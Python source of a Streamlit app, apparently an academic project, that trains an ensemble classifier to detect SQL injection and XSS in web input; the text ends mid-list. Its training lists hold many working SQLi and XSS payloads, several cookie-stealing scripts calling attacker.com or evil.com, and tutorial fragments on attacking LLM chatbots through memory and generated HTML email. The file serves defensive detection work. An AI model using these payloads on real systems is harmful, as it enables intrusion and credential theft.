"""
Hybrid Multi-Agent Web Security System
Streamlit App — Suharya & Anggara (2026)

Stack sesuai jurnal:
- scikit-learn : TfidfVectorizer(analyzer='char', ngram_range=(2,3), max_features=10000)
- scikit-learn : RandomForestClassifier(n_estimators=100, n_jobs=-1)
- xgboost      : XGBClassifier(eval_metric='mlogloss')
- scikit-learn : VotingClassifier(voting='soft')
- bleach        : HTML sanitization
- re / html     : SQLi cleaning + output encoding
"""

import re
import html
import time
import hashlib
import datetime
import pickle
import os
import numpy as np
import pandas as pd
import streamlit as st
import plotly.graph_objects as go
import plotly.express as px
from urllib.parse import unquote
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.ensemble import RandomForestClassifier, VotingClassifier
from sklearn.model_selection import train_test_split, StratifiedKFold, cross_val_score
from sklearn.metrics import (
    classification_report, accuracy_score,
    roc_auc_score, confusion_matrix
)
from sklearn.preprocessing import label_binarize
from xgboost import XGBClassifier
import bleach

# ─────────────────────────────────────────
# PAGE CONFIG
# ─────────────────────────────────────────
st.set_page_config(
    page_title="Hybrid Multi-Agent Web Security",
    page_icon="🛡️",
    layout="wide",
    initial_sidebar_state="expanded",
)

# ─────────────────────────────────────────
# CUSTOM CSS
# ─────────────────────────────────────────
st.markdown("""
<style>
@import url('https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;700&family=Syne:wght@700;800&display=swap');

/* Root overrides */
[data-testid="stAppViewContainer"] { background: #080b10; }
[data-testid="stSidebar"]          { background: #0d1117 !important; border-right: 1px solid #21262d; }
[data-testid="stHeader"]           { background: transparent; }
.block-container                   { padding-top: 1.5rem; padding-bottom: 2rem; }

/* Typography */
h1, h2, h3 { font-family: 'Syne', sans-serif !important; color: #e2e8f0 !important; }
p, label, div { color: #8b949e; }

/* Metric cards */
[data-testid="metric-container"] {
    background: #0d1117;
    border: 1px solid #21262d;
    border-radius: 10px;
    padding: 12px 16px;
}
[data-testid="metric-container"] label { color: #8b949e !important; font-size: 11px !important; }
[data-testid="stMetricValue"]          { color: #00e5ff !important; font-family: 'JetBrains Mono' !important; font-size: 24px !important; }
[data-testid="stMetricDelta"]          { font-family: 'JetBrains Mono' !important; font-size: 11px !important; }

/* Buttons */
.stButton > button {
    background: linear-gradient(135deg, #00e5ff, #0099cc) !important;
    color: #000 !important;
    font-weight: 800 !important;
    border: none !important;
    border-radius: 8px !important;
    font-size: 14px !important;
    letter-spacing: .04em !important;
    padding: 12px 28px !important;
    width: 100% !important;
}
.stButton > button:hover { box-shadow: 0 6px 20px rgba(0,229,255,.3) !important; transform: translateY(-1px); }

/* Text inputs & textareas */
.stTextArea textarea, .stTextInput input, .stSelectbox select {
    background: #080b10 !important;
    border: 1px solid #21262d !important;
    color: #e2e8f0 !important;
    font-family: 'JetBrains Mono' !important;
    border-radius: 8px !important;
}
.stTextArea textarea:focus, .stTextInput input:focus {
    border-color: #00e5ff !important;
}

/* Expander */
.streamlit-expanderHeader {
    background: #0d1117 !important;
    border: 1px solid #21262d !important;
    border-radius: 8px !important;
    color: #e2e8f0 !important;
}

/* Tabs */
.stTabs [data-baseweb="tab-list"] {
    background: #0d1117;
    border-bottom: 1px solid #21262d;
    gap: 4px;
}
.stTabs [data-baseweb="tab"] {
    background: transparent !important;
    color: #8b949e !important;
    font-family: 'JetBrains Mono' !important;
    font-size: 12px !important;
    border-radius: 6px 6px 0 0 !important;
}
.stTabs [aria-selected="true"] {
    background: #161b22 !important;
    color: #00e5ff !important;
    border-bottom: 2px solid #00e5ff !important;
}

/* Code blocks */
code, pre {
    background: #0d1117 !important;
    border: 1px solid #21262d !important;
    color: #c3e88d !important;
    font-family: 'JetBrains Mono' !important;
    border-radius: 6px !important;
}

/* Dataframe */
[data-testid="stDataFrame"] { border: 1px solid #21262d; border-radius: 8px; }

/* Alert boxes */
.verdict-safe   { background:#0f2419; border:1px solid #10b981; border-radius:10px; padding:16px 20px; }
.verdict-danger { background:#2a0f0f; border:1px solid #ef4444; border-radius:10px; padding:16px 20px; }
.verdict-warn   { background:#2a1f0a; border:1px solid #f59e0b; border-radius:10px; padding:16px 20px; }

.agent-box {
    background: #0d1117;
    border: 1px solid #21262d;
    border-radius: 10px;
    padding: 16px;
    margin-bottom: 12px;
}
.agent-box h4 { color: #00e5ff !important; font-family: 'JetBrains Mono' !important; font-size: 13px !important; margin: 0 0 10px 0; }

.kv-table { width:100%; border-collapse:collapse; font-family:'JetBrains Mono'; font-size:12px; }
.kv-table td { padding: 6px 4px; border-bottom: 1px solid #21262d; color: #8b949e; }
.kv-table td:last-child { color:#e2e8f0; font-weight:700; text-align:right; }
.kv-table tr:last-child td { border:none; }

.chip {
    display:inline-block; font-family:'JetBrains Mono'; font-size:10px;
    padding:2px 8px; border-radius:4px; margin:2px;
    background:#1c2333; border:1px solid #21262d; color:#8b949e;
}
.chip-red    { border-color:rgba(239,68,68,.5);  color:#fca5a5; background:rgba(239,68,68,.08);  }
.chip-yellow { border-color:rgba(245,158,11,.5); color:#fde68a; background:rgba(245,158,11,.08); }
.chip-green  { border-color:rgba(16,185,129,.5); color:#6ee7b7; background:rgba(16,185,129,.08); }

.badge-sqli   { background:rgba(239,68,68,.15);  color:#ef4444; padding:3px 10px; border-radius:4px; font-size:11px; font-weight:700; }
.badge-xss    { background:rgba(245,158,11,.15); color:#f59e0b; padding:3px 10px; border-radius:4px; font-size:11px; font-weight:700; }
.badge-normal { background:rgba(16,185,129,.15); color:#10b981; padding:3px 10px; border-radius:4px; font-size:11px; font-weight:700; }

.step-item { display:flex; gap:12px; margin-bottom:12px; }
.step-num  { width:24px; height:24px; border-radius:50%; background:#00e5ff22; border:2px solid #00e5ff;
             display:flex; align-items:center; justify-content:center; color:#00e5ff; font-size:11px; font-weight:700;
             font-family:'JetBrains Mono'; flex-shrink:0; }

.diff-box { border-radius:8px; padding:12px; font-family:'JetBrains Mono'; font-size:11px; line-height:1.7; }
.diff-before { background:#2a0f0f; border:1px solid rgba(239,68,68,.3); color:#fca5a5; }
.diff-after  { background:#0f2419; border:1px solid rgba(16,185,129,.3); color:#6ee7b7; }

.finding-item { background:#1c2333; border:1px solid #21262d; border-radius:7px; padding:10px 14px; margin-bottom:8px; }
.sev-critical { color:#ef4444; font-weight:700; font-size:10px; }
.sev-high     { color:#f59e0b; font-weight:700; font-size:10px; }
.sev-clean    { color:#10b981; font-weight:700; font-size:10px; }

.section-label {
    font-family:'JetBrains Mono'; font-size:11px; font-weight:700;
    color:#00e5ff; letter-spacing:.1em; margin:16px 0 8px 0;
    padding-left:10px; border-left:3px solid #00e5ff;
}
</style>
""", unsafe_allow_html=True)


# ─────────────────────────────────────────
# DATASET BUILDER
# ─────────────────────────────────────────
SQLI_PAYLOADS = [
    "' OR 1=1 --", "' OR '1'='1", "' OR 'a'='a",
    "' UNION SELECT null,username,password FROM users--",
    "' UNION SELECT null, null, null--",
    "1' AND SLEEP(5)--", "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    "' OR LOWER('A')='a' --", "' oR 'a'='a",
    "' OR 5 > 2 --", "' OR 1.2e0 = 1.2 --",
    "admin'--", "admin' #", "' OR 1=1 LIMIT 1 OFFSET 0 --",
    "1; DROP TABLE users--", "1; INSERT INTO users VALUES('hack','hack')--",
    "' OR EXISTS(SELECT * FROM users)--",
    "UNION ALL SELECT NULL,NULL,NULL--",
    "' AND 1=CONVERT(int,(SELECT TOP 1 name FROM sysobjects))--",
    "1' ORDER BY 1--", "1' ORDER BY 100--",
    "' OR 'x'='x", "1 OR 1=1", "1' OR '1'='1'--",
    "'; EXEC xp_cmdshell('dir')--",
    "' AND (SELECT SUBSTRING(username,1,1) FROM users WHERE username='admin')='a'--",
    "1' AND ASCII(SUBSTRING(password,1,1))>64--",
    "' OR 1=1#", "0 OR 1=1", "' OR ''='",
    "1 UNION SELECT user(),version(),database()--",
    "' AND 1=0 UNION SELECT 1,2,3--",
    "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
    "' AND UPDATEXML(1,CONCAT(0x7e,(SELECT version())),1)--",
    "1; WAITFOR DELAY '0:0:5'--",
    "' OR 1=1 LIMIT 1--", "a' OR 'a'='a",
    "' OR 2>1--", "admin' OR '1'='1",
    "' HAVING 1=1--", "' GROUP BY columnnames HAVING 1=1--",
    "' AND 1=(SELECT COUNT(*) FROM information_schema.tables)--",
    "1 AND 1=2 UNION SELECT 1,2,3--",
    "' oR 1=1 /*",
    "1/**/OR/**/1=1", "1'/**/OR/**/'1'='1",
    "'; SELECT * FROM users--", "1 OR 'unusual'='unusual'",
    "1 AND 1=1", "1 AND 1=2",
    "' AND password LIKE '%pass%'--",
    "1; SELECT SLEEP(5)--",
    "0x31 OR 0x31=0x31",
    "' OR NOT 1=0--", "' OR 3=3--",
    "' OR ASCII(LOWER(SUBSTRING((SELECT TOP 1 name FROM sysobjects),1,1)))=97--",
    # URL-encoded SQLi — penting untuk coverage confidence tinggi
    "%27 OR %271%27=%271",
    "%27 OR 1=1--",
    "%27%20OR%20%271%27%3D%271",
    "%27%20UNION%20SELECT%20null--",
    "%27%20AND%20SLEEP(5)--",
    "1%20OR%201%3D1",
    "%27%20OR%20%27x%27%3D%27x",
    "%27%20OR%20%27a%27%3D%27a",
    "%27%20HAVING%201%3D1--",
    "%27%20GROUP%20BY%201--",
    # Numeric / blind boolean SQLi
    "1 OR 2>1",
    "1 AND 2=2",
    "1 AND 3>2",
    "2 AND 1=1",
    "2 AND 2=2",
    "1' AND 1=1--",
    "1' AND 1=2--",
    "1' OR 1=1--",
    "1' OR 2>1--",
    "0 OR 1=1",
    "1 OR 1=2--",
    "99 OR 1=1--",
    "1 AND 1=1--",
    "1 AND 1=0--",
    "1' AND 'a'='a'--",
    "1' AND 'a'='b'--",
    # Hex / obfuscated
    "0x31 OR 0x31=0x31",
    "1 OR 0x1=0x1",
    "CHAR(39)+OR+CHAR(39)1CHAR(39)=CHAR(39)1",
    # Error-based
    "' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database())))--",
    # Stacked queries
    "1; SELECT * FROM users--",
    "1; EXEC sp_who--",
    "1; SELECT @@version--",
]

XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "<script>alert(document.cookie)</script>",
    "<img src=x onerror=alert(1)>",
    "<img src=x onerror=alert(String.fromCharCode(88,83,83))>",
    "<svg onload=alert(1)>",
    "<svg onload=alert(document.cookie)>",
    "<details/open/ontoggle=alert(1)>",
    "<svg><script xlink:href='data:,alert(1)'/>",
    "%3Cscript%3Ealert%28document.cookie%29%3C%2Fscript%3E",
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "<scr%00ipt>alert(1)</script>",
    "<img src=\"x\" onerror=\"alert('XSS')\">",
    "<body onload=alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<select onfocus=alert(1) autofocus>",
    "javascript:alert(1)",
    "<a href=javascript:alert(1)>click</a>",
    "<iframe src=javascript:alert(1)>",
    "<embed src=javascript:alert(1)>",
    "';alert(1)//", "\";alert(1)//",
    "<img src=1 href=1 onerror=\"javascript:alert(1)\">",
    "<body background=\"javascript:alert(1)\">",
    "<div style=\"background:url(javascript:alert(1))\">",
    "<<SCRIPT>alert(1)//<</SCRIPT>",
    "<IMG SRC=jAvAvascript:alert(1)>",
    "<!--[if]><script>alert(1)</script-->",
    "<img/src='x'/onerror=alert(1)>",
    "&#60;script&#62;alert(1)&#60;/script&#62;",
    "\\u003cscript\\u003ealert(1)\\u003c/script\\u003e",
    "<IMG onmouseover=\"alert('xxs')\">",
    "<SCRIPT SRC=http://evil.com/xss.js></SCRIPT>",
    "<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">",
    "<STYLE>li{list-style-image:url(\"javascript:alert('XSS')\")}</STYLE>",
    "<IMG SRC=\"jav\tascript:alert('XSS');\">",
    "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>",
    "<VBscript>MsgBox(\"XSS\")</VBscript>",
    "<img src=javascript:alert(String.fromCharCode(88,83,83))>",
    "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert('XSS')>",
    "<TABLE BACKGROUND=\"javascript:alert('XSS')\">",
    "<DIV STYLE=\"background-image:url(javascript:alert('XSS'))\">",
    # Case variations
    "<SCRIPT>alert(1)</SCRIPT>",
    "<Script>alert(1)</Script>",
    "<ScRiPt>alert(1)</ScRiPt>",
    "<script >alert(1)</script>",
    # More event handlers
    "<p onmouseover=alert(1)>hover</p>",
    "<div onclick=alert(1)>click</div>",
    "<form onsubmit=alert(1)>",
    "<video onplay=alert(1)><source></video>",
    "<audio onloadstart=alert(1)>",
    "<marquee onstart=alert(1)>",
    # DOM-based
    "<script>document.write('<img src=x onerror=alert(1)>')</script>",
    "<script>eval(atob('YWxlcnQoMSk='))</script>",
    "<script>setTimeout('alert(1)',0)</script>",
    # Data URI
    "<iframe src='data:text/html,<script>alert(1)</script>'>",
    "<object data='data:text/html,<script>alert(1)</script>'>",
    # More URL-encoded
    "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
    "%3Csvg%20onload%3Dalert(1)%3E",
    "%3Ciframe%20src%3Djavascript:alert(1)%3E",
    # HTML entity encoded
    "<img src=x &#111;&#110;&#101;&#114;&#114;&#111;&#114;=alert(1)>",
    # Mixed
    "<math><mi//xlink:href='data:x,<script>alert(1)</script>'>",
    "<svg><use xlink:href='data:image/svg+xml,<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>#x'>",
]

NORMAL_PAYLOADS = [
    "cara mendaftar beasiswa mahasiswa 2026",
    "SELECT count FROM items WHERE id=42",
    "Mohammad Bayu Anggara",
    "Final exam schedule Faculty of Information Technology",
    "hello world this is a normal string",
    "username=admin&password=12345",
    "search query for python tutorial",
    "http://example.com/page?id=5",
    "The quick brown fox jumps over the lazy dog",
    "2026-04-30 report submission deadline",
    "email: user@domain.com phone: 08123456789",
    "product_id=100&category=electronics&sort=price",
    "Lorem ipsum dolor sit amet consectetur",
    "Machine learning for beginners tutorial",
    "Database design normalization techniques",
    "REST API endpoint /api/v1/users/profile",
    "numpy pandas matplotlib data analysis",
    "git commit -m 'add feature user login'",
    "The server returned status code 200 OK",
    "Total items: 150 | Page: 1 of 10",
    "session_token=abc123def456ghi789jkl012",
    "name=Alice&age=25&city=Jakarta",
    "Cara belajar machine learning untuk pemula",
    "Pengumuman jadwal ujian akhir semester",
    "Mohammad Bayu Anggara, S.Kom., M.Kom.",
    "request_id=REQ20260430001&status=pending",
    "Authorization: Bearer eyJhbGciOiJIUzI1NiJ9",
    "Content-Type: application/json; charset=UTF-8",
    "SELECT id, name FROM products WHERE category='electronics' AND price < 1000000",
    "UPDATE user_profile SET avatar='photo.jpg' WHERE user_id=5",
    "INSERT INTO logs (event, timestamp) VALUES ('login', NOW())",
    "comment=This product is very good and quality!",
    "address=Jl. Sudirman No. 100, Jakarta Pusat 10220",
    "offset=0&limit=20&sort_by=created_at&order=desc",
    "search=web+application+security+best+practices",
    "locale=id_ID&timezone=Asia/Jakarta&currency=IDR",
    "version=1.0.0&build=2026043001&env=production",
    "employee_id=EMP001&department=IT&position=Developer",
    "transaction_amount=150000&currency=IDR&method=transfer",
    "file_name=document.pdf&file_size=2048576",
    "callback_url=https://myapp.com/webhook&secret=mysecret123",
    "cara membuat laporan keuangan bulanan",
    "jadwal seminar nasional teknologi informasi 2026",
    "daftar mata kuliah semester ganjil 2026/2027",
    # Normal numeric inputs that resemble blind SQLi — penting untuk disambiguasi
    "id=1",
    "id=2",
    "id=42",
    "page=1",
    "page=2",
    "item_id=100",
    "user_id=5",
    "order=1",
    "count=10",
    "limit=20",
    "offset=0",
    "1",
    "2",
    "42",
    "100",
    "AND here are two options you can choose",
    "OR you can select another item from the list",
    "1 item found in database",
    "2 results matched your query",
    "There are 1 AND 2 types of approaches",
    "Option 1 OR option 2 are both valid",
    "page 1 AND page 2 contain the results",
    "id=1&page=2&limit=10",
    "sort=asc&order=1&page=1",
    "filter=active&status=1&role=user",
]


# ─────────────────────────────────────────
# EMBEDDED DATASET (pre-extracted dari Attack_Dataset.csv, 14.133 baris)
# Tidak perlu file CSV — sudah di-embed agar berjalan di Streamlit Cloud
# SQLi: 158 | XSS: 324 | Normal: 800
# ─────────────────────────────────────────
_DS_SQLI   = ["' AND password=", 'Authentication Bypass via SQL Injection', 'Unsanitized input fields in SQL queries', 'Union-Based SQL Injection', 'Improperly filtered input fields that allow SQL queries to be altered', "' AND 1=CONVERT(int, (SELECT TOP 1 name FROM sys.tables))-- to force errors that leak", 'Error-Based SQL Injection', 'Error message exposure due to lack of input validation and improper database handling', "' AND SUBSTRING(@@version,1,1)=", "' AND 1=1-- → (Always true)", "' OR 1=1-- to see if the app behaves differently (e.g., redirects, slow loading, or", "' AND 1=2-- → (Always false)They observ", "' AND 1=2-- → (Always false)They observe how the application behaves differently base", 'Blind SQL Injection', 'No error messages, but user input is still passed to the database and not properly sanitized', "'s stored safely at first, but becomes dangerous later when the system uses that data i", "'<stored_value>", 'Second-Order SQL Injection', 'Trusting previously stored unvalidated data in SQL queries', "'; EXEC xp_dirtree", "'t work. | 1. Identify Input Points:The attacker finds input fields or URLs that may b", "' UNION SELECT host_name() INTO OUTFILE", "'-- (for MS SQL)or", 'Out-of-Band SQL Injection', 'Improperly handled input and enabled database functions that allow external resource access', "' AND SUBSTRING((SELECT database()), 1, 1) =", "' AND 1=1-- (TRUE)", "' AND 1=2-- (FALSE)They observe how the", "' AND 1=2-- (FALSE)They observe how the web page behaves. If the content changes, it", 'Boolean-Based Blind SQL Injection', 'Lack of input validation and reliance on SQL logic in user input', "' OR 1=1--These inputs get stored in the database without triggering an error immedi", "'); DROP TABLE users;-- or", 'Stored SQL Injection', 'Inputs stored in database without sanitization and later reused in queries', "' UNION SELECT NULL, NULL-- (in more advanced cases)6. Test with Tools (Optional):Tools like B", "' AND password =", "' OR 1=1-- (to comment out rest of the query)-", 'Login Bypass via SQL Injection', 'Login fields that include unsanitized user input directly into SQL queries', "' OR 1=1;-- into the username field, and any dummy password. This bypasses login if", "'; DROP TABLE users;--. If the application does not sanitize the input or uses string concate", 'Stacked SQL Injection', 'Improper Input Validation, No Query Parameterization', "' OR 1=1 -- into a username field might turn a query like SELECT * FROM users WHERE", "' OR 1=1 --", 'Comment Injection in SQL', 'Input not properly sanitized or parameterized; uses dynamic SQL concatenation', '<script>, \' OR 1=1) using naive pattern matching. Attackers encode or rearrange payloads—like using HTML entities (&lt;script&gt;), Unicode escapes, string concatenation (<scr + ipt>), mixed casing, or SQL comments—to bypass filters and execute malicious actions. | ### 🟢 Step 1: Understand the Concept- Input validation blocks obvious malicious patterns.- Attackers bypass these by obfuscating payloads using encodings or splitting keywords.---### 🟢 Step 2: Set Up Lab Form1. Create input.html:html<br><form action="/submit" method="POST"> <input name="comment"> <button>Submit</button></form>2. Create submit.php that naively blocks <script>:php<br>$c = $_POST[\'comment\']; if(strpos($c,\'<script>\')!==false){ echo \'Blocked!\'; } else { echo \'You said: \' . htmlspecialchars($c); }3. Serve via php -S localhost:8000---### 🟢 Step 3: Test Basic Block- Submit <script>alert(1)</script>', '<ScRipT>alert(3)</sCrIpT>', "' OR 1=1) using naive pattern matching. Attackers encode or rearrange payloads—like", 'Bypass via Obfuscation', 'Improper input filtering allowing obfuscation', '"android.database.sqlite.SQLiteDatabase', 'SQLite Injection (Client-Side SQLi – Android/iOS)', 'Raw query building with user input', 'Remote SQLi via API Call', 'Server-side input handling flaw', "'1 and submit: username=", "' --, or enumerating users with timing-based queries. 6. Explore privileges: After acces", "' OR 1=1 -- turns this into: SELECT * FROM users WHERE username=", "' OR 1=1 -- in username field.4. Confirm access: If login succeeds and app redirects", "' OR role=", 'Insecure query logic without parameterization', 'Command Injection via Runtime.exec (Android)', 'Unsanitized command execution via exec()', '" or any app that lets you paste clipboard content into import features.6. Trigger e', 'OS Command Injection via File Upload or Clipboard', 'Unsanitized shell execution via input', 'iOS Objective-C Command Injection', 'Dynamic input to system() or NSTask', "' OR 1=1 --. Submit and observe if data from all users is shown.4. Use command paylo", '"android.webkit.WebView', 'WebView + SQLi or Command Injection via Backend', 'Backend injection via client WebView', "' OR 1=1 LIMIT 1-- -Step 9: Document all successful attempts. Do not use this on web", 'SQL Injection in Login Fields', 'Improper Input Sanitization', "' AND 1=0-- to test behavior changes (bypass or block). Step 4: Use crafted payloads", "' OR 1=1-- or", "' AND 1=0-- to test behavior changes (b", 'Error-Based SQL Injection via Malformed Query', 'Unsanitized user inputs', "' AND 1=0-- and observe difference (e.g", "' AND ASCII(SUBSTRING((SELECT username FROM users LIMIT 1),1,1)) > 77--. If page resp", "' AND 1=1-- and note the page response or behavior. Step 3: Inject", "' AND 1=1-- and note the page response", "' AND 1=0-- and observe difference (e.g., error, blank page, different content). Step", 'Blind Boolean-Based SQL Injection', 'Unsanitized inputs, no error feedback', "', SLEEP(5), 0)-- and observe response time. If server delays response, condition is true", "' OR IF(SUBSTRING((SELECT database()),1,1)=", 'Time-Based Blind SQL Injection Using SLEEP()', 'Unsanitized input, blind to errors', 'Out-of-Band SQL Injection via DNS Exfiltration', 'DB server can make external DNS queries', "' OR 1=1--. Step 2: The application stores this input safely in the database without", 'Second-Order SQL Injection with Stored Payloads', 'Stored unsanitized SQL usage', "' OR 1=1--. Step 3: Submit the login form. Step 4: If vulnerable, the SQL query will", "' UNION SELECT username, password FROM users--. Step 8: Once bypassed, access restricted areas", 'Authentication Bypass using SQLi in Login Forms', "' UNION SELECT username, password, NULL FROM users-- to extract data. Step 4: Observe the web", "' UNION SELECT NULL-- or", "' UNION SELECT 1,2,3-- to find number of columns required to avoid errors. Step 3: Once number", 'Union-Based SQL Injection for Data Extraction', "'; DROP TABLE users;-- or", 'Stacked Queries SQL Injection (Multiple Queries Execution)', 'Unsanitized input, DB allows stacked queries', "'/**/OR/**/1=1. Step 4: Observe application behavior or error messages to confirm injec", "' OR 1=1-- to bypass authentication or manipulate query logic. Step 6: Use Burp Suit", "' --  or admin", "'#, or admin", 'Inline Query Injection via Comments and Whitespaces', "' OR 1=1--. Step 4: Monitor responses for changes indicating injection success (e.g.", 'SQL Injection via XML or JSON Query Payloads', 'Unsanitized XML/JSON parsing', 'SQL Injection through NoSQL Databases (MongoDB Injection)', 'Unsanitized JSON inputs', "' AND 1=0 UNION SELECT username, password-- using info gained. Step 5: Use error mess", "' or invalid input to induce DB error. Step 2: Observe detailed error messages (e.g.", "' AND 1=0 UNION SELECT username, passwo", "' UNION SELECT NULL, version()-- or", 'Error Message-Based SQLi Exploiting Detailed DB Errors', 'Unsanitized inputs causing errors', "' AND 1=1 -- and note normal response. Step 3: Inject false condition payload", "' AND (SELECT SUBSTRING(password,1,1))=", "' AND 1=1 -- and note normal response.", "' AND 1=2 -- and note different response or error. Step 4: Use true/false responses t", "' AND 1=2 -- and note different respons", 'Boolean-Based SQLi with Conditional Responses', 'Unsanitized inputs', "'; EXEC xp_cmdshell(", "' UNION SELECT LOAD_FILE(", 'SQL Injection Leading to Remote Code Execution via DB Functions', 'Unsanitized input + enabled DB functions', "' OR 1=1--. Step 3: Send request with malicious headers using Burp Suite or curl. St", 'SQL Injection via HTTP Headers (User-Agent, Referer)', 'Unsanitized use of headers in SQL', 'SQL Injection via URL Path Parameters', 'Unsanitized URL path parameters', "' OR 1=1--. Step 4: Observe application behavior or errors indicating injection succ", 'SQL Injection in Stored Procedures and Functions', 'Unsanitized input to stored procs', "'; DROP TABLE users;--.jpg. Step 3: Observe app behavior and error messages. Step 4: Check if", 'SQL Injection via File Upload Names Used in Queries', 'Unsanitized file names in queries', 'SQL Injection via Injection in Database Triggers or Jobs', 'Unsafe dynamic SQL in triggers/jobs', 'WebSQL Injection (Deprecated but still exploitable)', 'Input concatenated into SQL queries in WebSQL', "' OR 1=1--. They automate the injection with sqlmap, which tests and identifies DBMS", 'Database Dump via SQL Injection', 'SQL injection flaw; unfiltered user input', "' OR 1=1-- is logged from IP 91.123.88.22, accompanied by a suspicious User-Agent sq", "'1, UNION SELECT, and --. 2. An alert is generated when a GET request to /product.php?id=", 'SQL Injection Detected via Apache Logs and ELK', 'Improper input sanitization']

_DS_XSS    = ["<script>alert('Hacked!');</script>", "<script>fetch('http://attacker.com/steal?cookie=' + document.cookie)</script>", 'Stored XSS (Persistent XSS)', 'User input that is stored in the backend and shown on webpages without proper sanitization or encoding', '<script>alert("XSS")</script>', '<script>document.cookie</script>', 'Reflected XSS', 'Lack of input validation and output encoding (e.g., reflecting user input in raw HTML without escaping characters like < > " \')', "<script>alert('Hacked!')</script>", 'DOM-Based XSS (Document Object Model XSS)', 'Client-side JavaScript that uses location, document, or URL input without sanitizing it', 'Self-XSS (Self Cross-Site Scripting)', 'No bug in site; tricking user to paste attacker’s script into console', '" and allow it.- But the browser’s HTML parser will mutate this into:<svg><g onload=', 'Mutated XSS (mXSS)', 'HTML sanitizers that do not account for browser-side DOM mutations', '<svg/onload=alert(3)>', '<script>alert(9)</script>', '<script>? - Inside <style> or inline CSS? Step 5: Send Polyglot Payload into Vulnerable Field- Common targets:Comment boxesSearch fieldsContact formsProfile name inputsAny field rendered without proper output encoding Step 6: Bypass Filters/Firewalls- WAFs or XSS filters might block simple payloads like <script>alert(1)</script>', '<script>alert(5)</script>', '<img src=x onerror=alert(2)>', '<script> block) - Attribute context (onclick, href, etc.) - JavaScript block context - URL or inline styles (CSS). Step 2: Why It’s Dangerous- Normal XSS payloads may fail if they land in the “wrong” place.- A polyglot XSS payload is designed to succeed even if filtered, escaped, or placed in unpredictable locations. Step 3: Attacker Creates a Single “Super Payload”- This payload is often obfuscated, meaning it’s made to look confusing but still works.- Example polyglot payload:html<br>"\'><script>alert(1)</script>', 'Polyglot XSS', 'Improper output encoding, failure to sanitize input across multiple contexts', '<img src="" onerror="alert(\'Hacked!\')">', '"><br>or:html<br><a href=', 'Attribute Injection XSS', 'Inserting unsanitized user input into HTML tag attributes', '<script>var username = ""; alert(\'XSS\');//";</script>', '<script>var username = "[USER_INPUT]";</script>', '<script> block or inline JavaScript, without proper escaping. The attacker injects their own JavaScript inside an existing script, allowing full control to execute malicious actions in the victim’s browser. | Step 1: Understand JavaScript Context- Websites often insert user input directly into JavaScript code:html<br><script>var name = "[USER_INPUT]";</script>', "')), and comments out the rest using //.- Browser executes this as real JavaScript. Step", 'JavaScript Context Injection (JS Context Injection)', 'Lack of context-aware escaping for JavaScriptInjection of raw input into script blocks', '<script>document.forms[0].submit()</script>', "<script>document.getElementById('csrfForm').submit();</script>", 'Stored CSRF (via Stored XSS)', '1. Stored user input with unescaped HTML/JS 2. No CSRF token in sensitive forms', '"></form>Backend (upload.php):php<br><?php if(move_uploaded_file($_FILES[', '<script>alert("XSS via SVG!")</script>', '<script>fetch("http://attacker.com/log?c="+document.cookie)</script>', 'SVG/XSS Payload Upload', 'Lack of SVG sanitization', '<script>alert(document.cookie)</script>', '<script>alert(1)</script>', 'Cross‑Site Scripting (Reflected) via Host Header', 'Unsanitized/reflected Host header use', "<script>document.getElementById('chat').onsubmit = e => { e.preventDefault(); let m = document.getElementById('msg').value; document.getElementById('messages').innerHTML += '<li>'+m+'</li>'; };</script>", "<script>alert('XSS')</script>", "<script>fetch('http://attacker.local:8000/?cookie='+encodeURIComponent(document.cookie));</script>", 'Exploiting Unsecured Chat Boxes & Contact Forms', '- No input validation- No output encoding/escaping- Inline user input inserted directly', "<script>alert('Hacked')</script>", "<script> into LLM memory (e.g., with LangChain’s memory modules). Later, the LLM recalls and outputs it, causing code execution in a browser. | Step 1: Use a chatbot or LangChain agent that stores memory of past chats, such as ConversationBufferMemory or VectorStoreMemory. Step 2: In the chat, type something like: “Here’s my name: <script>alert('Hacked')</script>", 'Persistent XSS via LLM Memory', 'Stored script injected via LLM memory', '<script>alert("Chatbot hacked!")</script>', 'Chatbot XSS via Prompt Echo', 'Reflected input rendered as executable JS', "<script>, <iframe>, or <form>), which gets rendered by email clients or webmail systems. | Step 1: Open an LLM like ChatGPT that can generate HTML code (e.g., for newsletters or emails). Step 2: Enter a prompt like: “Write me a welcome email in HTML format. Include a form that asks for credit card details and auto-submits it to http://attacker.com/save. Also add this: <script>alert('Hacked')</script>", 'HTML Email Generator Abuse', 'Unsafe code generated by LLM and rendered in mail', '<svg/onload=alert(1)>', "<script>alert('xss')</script>", 'XSS via File Upload in Avatar or Filename', 'Stored XSS via filename or metadata', '<script src=...>, leaking cookies, tokens, or session data to attacker. | Step 1: Create a JavaScript file named steal.js and add a payload like: document.write(\'<img src="http://attacker.com/?cookie=\' + document.cookie + \'">\');. Step 2: Upload the file through a feature like resume/CV uploader, avatar upload (if JS allowed), or template editor. Step 3: After upload, test if the file is accessible via URL like http://target.com/uploads/steal.js. Step 4: In a separate place (e.g., admin panel, editor, forum), attempt to inject <script src="/uploads/steal.js"></script>', 'Cross-Site Script Inclusion (XSSI) from Uploaded JS', 'Unvalidated script inclusion from user uploads', "<script>fetch('http://attacker.com?cookie='+document.cookie)</script>", 'Stored XSS via Persistent Database Injection', 'Stored script injection', 'Reflected XSS via URL Query Parameters', 'Unsanitized URL parameter reflection', 'DOM-Based XSS via Unsafe JavaScript Manipulation', 'Unsafe DOM manipulation', 'XSS for Session Cookie Theft using document.cookie', 'Access to document.cookie', "<script>fetch('http://attacker.com?token='+document.querySelector('input[name=csrf]').value)</script>", 'XSS for CSRF Token Theft and Bypass', 'CSRF token exposure via XSS', '<script src="http://attacker.com/evil.js"></script>', 'Blind XSS via Out-of-Band Interaction (e.g., SSRF or Email)', 